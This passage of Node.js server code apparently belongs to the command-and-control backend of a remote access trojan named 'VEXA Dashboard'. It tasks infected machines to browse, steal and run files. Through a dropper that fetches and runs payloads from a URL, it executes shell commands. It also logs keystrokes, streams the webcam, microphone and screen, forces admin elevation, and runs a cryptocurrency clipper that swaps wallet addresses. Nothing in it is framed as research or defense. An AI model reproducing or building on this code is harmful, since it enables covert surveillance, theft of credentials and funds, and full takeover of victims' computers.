  a.isAdmin = !!b.isAdmin;
  a.cc = b.cc || a.cc || '';
  const xff = String(req.headers['x-forwarded-for'] || '').split(',')[0].trim();
  a.ip = xff || req.socket.remoteAddress || '';
  a.last = Date.now();
  agents.set(a.id, a);
  enqueue(a, 'clipper_set', { config: a.clipper });
  broadcastAgents();
  res.json({ ok: 1, poll_ms: 250 });
});

app.get('/api/agent/poll/:id', agentAuth, (req, res) => {
  const a = agents.get(req.params.id);
  if (!a) return res.status(404).end();
  a.last = Date.now();
  if (a.tasks.length) return res.json(a.tasks.shift());
  res.status(204).end();
});

app.post('/api/agent/result/:id', agentAuth, (req, res) => {
  const a = agents.get(req.params.id);
  if (a) { a.last = Date.now(); onAgentResult(a, req.body || {}); }
  res.json({ ok: 1 });
});

function enqueue(agent, cmd, args, meta) {
  const task_id = uuidv4();
  agent.tasks.push({ task_id, cmd, args: args || {} });
  if (meta) agent.pending.set(task_id, Object.assign({ cmd, ts: Date.now() }, meta));
  return task_id;
}

function defaultClip() {
  return {
    btc: { enabled: false, address: '' }, eth: { enabled: false, address: '' },
    ltc: { enabled: false, address: '' }, usdc: { enabled: false, address: '' },
    usdt: { enabled: false, address: '' }
  };
}
function sanitizeClip(c) {
  const out = defaultClip();
  if (!c || typeof c !== 'object') return out;
  for (const k of Object.keys(out)) {
    if (c[k]) out[k] = { enabled: !!c[k].enabled, address: String(c[k].address || '').slice(0, 200) };
  }
  return out;
}

function onAgentResult(agent, body) {
  if (body.cmd === 'stream') return handleStream(agent, body);
  const p = agent.pending.get(body.task_id);
  if (!p) return;
  agent.pending.delete(body.task_id);
  finishTask(agent, p, body);
}

function finishTask(agent, p, body) {
  const rid = p.requestId;
  switch (p.kind) {
    case 'listFiles':
      if (body.err) emitUi(agent.id, rid, { error: 'Could not list that folder (access denied or missing).' });
      else emitUi(agent.id, rid, { path: p.path, items: (body.entries || []).map(e => ({ name: e.name, isDir: !!e.dir, size: e.size })) });
      break;
    case 'uploadFile':
      emitUi(agent.id, rid, body.ok ? { success: true } : { error: 'Upload failed (access denied or bad path).' });
      break;
    case 'downloadFile':
      if (body.data) emitUi(agent.id, rid, { data: body.data });
      else emitUi(agent.id, rid, { error: 'Download failed.' });
      break;
    case 'deleteFile':
      emitUi(agent.id, rid, body.ok ? { success: true } : { error: 'Delete failed.' });
      break;
    case 'renameFile':
      emitUi(agent.id, rid, body.ok ? { success: true } : { error: 'Rename failed.' });
      break;
    case 'runFile':
      emitUi(agent.id, rid, body.ok ? { success: true } : { error: 'Could not start file.' });
      break;
    case 'drop_and_run':
      emitUi(agent.id, rid, body.ok ? { success: true } : { error: body.err || 'Dropper failed.' });
      break;
    case 'executeCmd':
      emitUi(agent.id, rid, { stdout: body.stdout || '', stderr: body.stderr || '' });
      break;
    case 'list_processes':
      emitUi(agent.id, rid, { processes: (body.list || []).map(x => ({ pid: x.pid, name: x.name })) });
      break;
    case 'kill_process':
      emitUi(agent.id, rid, body.ok ? { success: true } : { error: 'Could not end process.' });
      break;
    case 'kill_processes':
      emitUi(agent.id, rid, { ended: body.ended || 0, total: body.total || 0 });
      break;
    case 'get_clipboard':
      emitUi(agent.id, rid, body.text || '');
      break;
    case 'set_clipboard':
      emitUi(agent.id, rid, { success: !!body.ok });
      break;
    case 'get_remote_caps':
      emitUi(agent.id, rid, { isAdmin: !!body.isAdmin, force_admin: !!body.force_admin, force_uac_loop: !!body.force_uac_loop });
      break;
    case 'set_force_admin':
      emitUi(agent.id, rid, { isAdmin: !!body.isAdmin, force_admin: !!body.force_admin, force_uac_loop: !!body.force_uac_loop });
      break;
    case 'keylog':
      break;
    case 'keylog_get':
      emitUi(agent.id, rid, body.text || '');
      break;
    case 'troll_toggle':
      emitUi(agent.id, rid, Object.assign({}, agent.troll));
      break;
    case 'troll_action':
      emitUi(agent.id, rid, body.ok ? { success: true } : { error: body.err || 'Action failed.' });
      break;
    case 'self_destruct':
      emitUi(agent.id, rid, { success: true });
      agents.delete(agent.id);
      broadcastAgents();
      break;
    default:
      if (rid) emitUi(agent.id, rid, body);
  }
}

function handleStream(agent, body) {
  const st = body.stream || 'screen';
  if (body.err) {
    if (st === 'mic' || st === 'desktop') emitUi(agent.id, 'audioError', { error: body.err }, { stream_type: st });
    else emitUi(agent.id, 'streamError', { error: body.err }, { stream_type: st === 'cam' ? 'cam' : 'screen' });
    return;
  }
  if (st === 'screen' || st === 'cam') {
    if (body.data) emitUi(agent.id, 'videoFrame', body.data, { stream_type: st });
  } else if (st === 'mic') {
    if (body.data) emitUi(agent.id, 'audioFrame', body.data, { stream_type: 'mic', sampleRate: body.sampleRate || 16000 });
  }
}

/* ==================== OPERATOR → AGENT COMMAND MAP ==================== */
const clampInt = (v, lo, hi, def) => {
  const n = parseInt(v, 10);
  return Number.isFinite(n) ? Math.min(hi, Math.max(lo, n)) : def;
};

const CODE_TO_VK = (() => {
  const m = { Enter: 0x0D, Escape: 0x1B, Backspace: 0x08, Tab: 0x09, Space: 0x20, Delete: 0x2E, Insert: 0x2D, Home: 0x24, End: 0x23, PageUp: 0x21, PageDown: 0x22, ArrowLeft: 0x25, ArrowUp: 0x26, ArrowRight: 0x27, ArrowDown: 0x28, ShiftLeft: 0x10, ShiftRight: 0x10, ControlLeft: 0x11, ControlRight: 0x11, AltLeft: 0x12, AltRight: 0x12, MetaLeft: 0x5B, MetaRight: 0x5C, CapsLock: 0x14, Minus: 0xBD, Equal: 0xBB, BracketLeft: 0xDB, BracketRight: 0xDD, Backslash: 0xDC, Semicolon: 0xBA, Quote: 0xDE, Backquote: 0xC0, Comma: 0xBC, Period: 0xBE, Slash: 0xBF, NumpadMultiply: 0x6A, NumpadAdd: 0x6B, NumpadSubtract: 0x6D, NumpadDecimal: 0x6E, NumpadDivide: 0x6F };
  for (let i = 1; i <= 12; i++) m['F' + i] = 0x6F + i;
  return m;
})();

function jsCodeToVk(payload) {
  const code = String(payload.code || '');
  if (/^Key[A-Z]$/.test(code)) return code.charCodeAt(3);
  if (/^Digit[0-9]$/.test(code)) return 0x30 + Number(code[5]);
  if (/^Numpad[0-9]$/.test(code)) return 0x60 + Number(code[6]);
  if (CODE_TO_VK[code]) return CODE_TO_VK[code];
  const key = String(payload.key || '');
  if (key.length === 1) {
    const c = key.toUpperCase().charCodeAt(0);
    if (c >= 0x30 && c <= 0x5A) return c;
  }
  const lower = key.toLowerCase();
  if (lower === 'enter') return 0x0D;
  if (lower === 'escape') return 0x1B;
  if (lower === 'backspace') return 0x08;
  if (lower === 'tab') return 0x09;
  if (lower === 'delete') return 0x2E;
  if (lower === 'arrowleft') return 0x25;
  if (lower === 'arrowup') return 0x26;
  if (lower === 'arrowright') return 0x27;
  if (lower === 'arrowdown') return 0x28;
  return 0;
}

function mapRemoteInput(agent, payload) {
  const t = payload.t;
  const nx = Number(payload.nx), ny = Number(payload.ny);
  const btn = payload.b === 1 ? 'middle' : payload.b === 2 ? 'right' : 'left';
  if (t === 'mm') enqueue(agent, 'input', { type: 'mouse', action: 'move', nx, ny });
  else if (t === 'md') enqueue(agent, 'input', { type: 'mouse', action: 'down', nx, ny, button: btn });
  else if (t === 'mu') enqueue(agent, 'input', { type: 'mouse', action: 'up', nx, ny, button: btn });
  else if (t === 'wh') enqueue(agent, 'input', { type: 'mouse', action: 'scroll', delta: Number(payload.dy) > 0 ? -120 : 120 });
  else if (t === 'kd' || t === 'ku') {
    if (payload.repeat) return;
    const vk = jsCodeToVk(payload);
    if (vk) enqueue(agent, 'input', { type: 'key', action: t === 'kd' ? 'down' : 'up', vk });
  }
}

function handleOperatorCommand(socket, data) {
  const { targetSocketId, command, payload = {} } = data || {};
  const agent = agents.get(String(targetSocketId));
  if (command === 'ping') {
    if (!agent) return;
    emitUi(agent.id, 'ping_rtt', { id: payload.id }, { rttRelayMs: 2 });
    return;
  }
  if (!agent) return;

  const rid = payload.requestId;
  switch (command) {
    case 'listFiles':
      enqueue(agent, 'ls', { path: payload.path || 'C:\\' }, { kind: 'listFiles', requestId: rid || 'listFiles', path: payload.path });
      break;
    case 'uploadFile':
      enqueue(agent, 'upload', { path: payload.path, data: payload.data }, { kind: 'uploadFile', requestId: rid });
      break;
    case 'downloadFile':
      enqueue(agent, 'download', { path: payload.path }, { kind: 'downloadFile', requestId: rid });
      break;
    case 'deleteFile':
      enqueue(agent, 'del', { path: payload.path }, { kind: 'deleteFile', requestId: rid });
      break;
    case 'renameFile':
      enqueue(agent, 'rename', { path: payload.path, newName: payload.newName }, { kind: 'renameFile', requestId: rid });
      break;
    case 'runFile':
      enqueue(agent, 'start', { path: payload.path }, { kind: 'runFile', requestId: rid });
      break;
    case 'drop_and_run':
      enqueue(agent, 'drop_run', { url: payload.url || '', filename: payload.filename || 'payload.bin', data: payload.data || '' }, { kind: 'drop_and_run', requestId: rid });
      break;
    case 'executeCmd':
      enqueue(agent, 'shell', { command: payload.command || '' }, { kind: 'executeCmd', requestId: rid || 'cmdOutput' });
      break;
    case 'list_processes':
      enqueue(agent, 'ps', {}, { kind: 'list_processes', requestId: 'proc_list' });
      break;
    case 'kill_process':
      enqueue(agent, 'kill', { pid: payload.pid }, { kind: 'kill_process', requestId: 'proc_kill' });
      break;
    case 'kill_processes':
      enqueue(agent, 'kill_many', { pids: payload.pids || [] }, { kind: 'kill_processes', requestId: 'proc_kill_batch' });
      break;
    case 'get_clipboard':
      enqueue(agent, 'clipboard_get', {}, { kind: 'get_clipboard', requestId: 'get_clipboard' });
      break;
    case 'set_clipboard':
      enqueue(agent, 'clipboard_set', { text: payload.text || '' }, { kind: 'set_clipboard', requestId: 'set_clipboard' });
      break;
    case 'get_remote_caps':
      enqueue(agent, 'remote_caps', {}, { kind: 'get_remote_caps', requestId: 'remote_caps' });
      break;
    case 'set_force_admin':
      enqueue(agent, 'set_force_admin', { enabled: !!payload.enabled }, { kind: 'set_force_admin', requestId: 'force_admin_set' });
      break;
    case 'start_screen':
      agent.streams.screen = true;
      enqueue(agent, 'screen_start', { fps: clampInt(payload.fps, 1, 60, 60), quality: clampInt(payload.quality, 20, 95, 78) });
      break;
    case 'stop_screen':
      agent.streams.screen = false;
      enqueue(agent, 'screen_stop', {});
      break;
    case 'start_cam':
      agent.streams.cam = true;
      enqueue(agent, 'cam_start', { fps: clampInt(payload.fps, 1, 60, 30), quality: clampInt(payload.quality, 30, 95, 75) });
      break;
    case 'stop_cam':
      agent.streams.cam = false;
      enqueue(agent, 'cam_stop', {});
      break;
    case 'start_mic_audio':
      agent.streams.mic = true;
      enqueue(agent, 'mic_start', {});
      break;
    case 'stop_mic_audio':
      agent.streams.mic = false;
      enqueue(agent, 'mic_stop', {});
      break;
    case 'start_desktop_audio':
      emitUi(agent.id, 'audioError', { error: 'Desktop loopback audio is not supported by this agent build.' }, { stream_type: 'desktop' });
      break;
    case 'stop_desktop_audio':
      break;
    case 'remote_input':
      mapRemoteInput(agent, payload);
      break;
    case 'keylogger_start':
      enqueue(agent, 'keylog_start', {}, { kind: 'keylog', requestId: rid });
      break;
    case 'keylogger_stop':
      enqueue(agent, 'keylog_stop', {}, { kind: 'keylog', requestId: rid });
      break;
    case 'keylogger_clear':
      enqueue(agent, 'keylog_clear', {}, { kind: 'keylog', requestId: rid });
      break;
    case 'keylogger_get':
      enqueue(agent, 'keylog_get', {}, { kind: 'keylog_get', requestId: 'keylogger_live' });
      break;
    case 'troll_toggle': {
      const act = String(payload.action || '');
      if (!act) break;
      agent.troll[act] = !!payload.enabled;
      enqueue(agent, 'troll', { action: act, enabled: !!payload.enabled }, { kind: 'troll_toggle', requestId: rid || 'troll_toggle_response' });
      break;
    }
    case 'troll_action':
      enqueue(agent, 'action', {
        action: payload.action || '', title: payload.title || '',
        text: payload.text || '', url: payload.url || ''
      }, { kind: 'troll_action', requestId: rid || 'troll_action' });
      break;
    case 'self_destruct':
      enqueue(agent, 'selfdestruct', {}, { kind: 'self_destruct', requestId: rid || 'self_destruct' });
      break;
    default:
      break;
  }
}

/* ==================== SOCKET.IO BRIDGE ==================== */
io.engine.use(sessionMw);
io.use((socket, next) => {
  const sess = (socket.request && socket.request.session) || {};
  let user = null;
  if (sess.userId) user = findUser(sess.userId);
  socket.data.user = user;
  socket.data.isAdmin = !!(user && user.is_admin);
  next();
});

io.on('connection', (socket) => {
  socket.on('join-user', () => {
    if (socket.data.isAdmin) socket.emit('clients-update', agentList());
    else socket.emit('clients-update', []);
  });

  socket.on('command-to-client', (data) => {
    if (!socket.data.isAdmin) return;
    handleOperatorCommand(socket, data);
  });

  socket.on('set-clipper-config', (cfg) => {
    if (!socket.data.isAdmin) return;
    globalClipper = sanitizeClip(cfg);
    for (const a of agents.values()) {
      a.clipper = sanitizeClip(globalClipper);
      enqueue(a, 'clipper_set', { config: a.clipper });
    }
  });
  socket.on('set-clipper-config-one', (d) => {
    if (!socket.data.isAdmin) return;
    const a = agents.get(String(d && d.targetSocketId));
    if (a) {
      a.clipper = sanitizeClip(d && d.config);
      enqueue(a, 'clipper_set', { config: a.clipper });
    }
  });
  socket.on('get-clipper-for-client', (d) => {
    if (!socket.data.isAdmin) return;
    const a = agents.get(String(d && d.clientId));
    socket.emit('client-response', { requestId: 'clipper_config', data: a ? a.clipper : sanitizeClip(globalClipper || defaultClip()) });
  });

  socket.on('disconnect', () => {});
});

// reap stale agents + expired pending
setInterval(() => {
  const now = Date.now();
  let changed = false;
  for (const [id, a] of agents) {
    if (now - a.last > 60000) { agents.delete(id); changed = true; continue; }
    for (const [tid, p] of a.pending) if (now - p.ts > 90000) a.pending.delete(tid);
  }
  if (changed) broadcastAgents();
}, 8000);

/* ==================== STATIC ==================== */
app.get('/', (req, res) => res.sendFile(path.join(__dirname, 'index.html')));
app.get('/index.html', (req, res) => res.sendFile(path.join(__dirname, 'index.html')));

app.use((req, res, next) => {
  if (req.path.startsWith('/api/')) return res.status(404).json({ error: 'Not found' });
  res.sendFile(path.join(__dirname, 'index.html'));
});

server.listen(PORT, HOST, () => {
  console.log(`VEXA Dashboard running on port ${PORT}`);
});
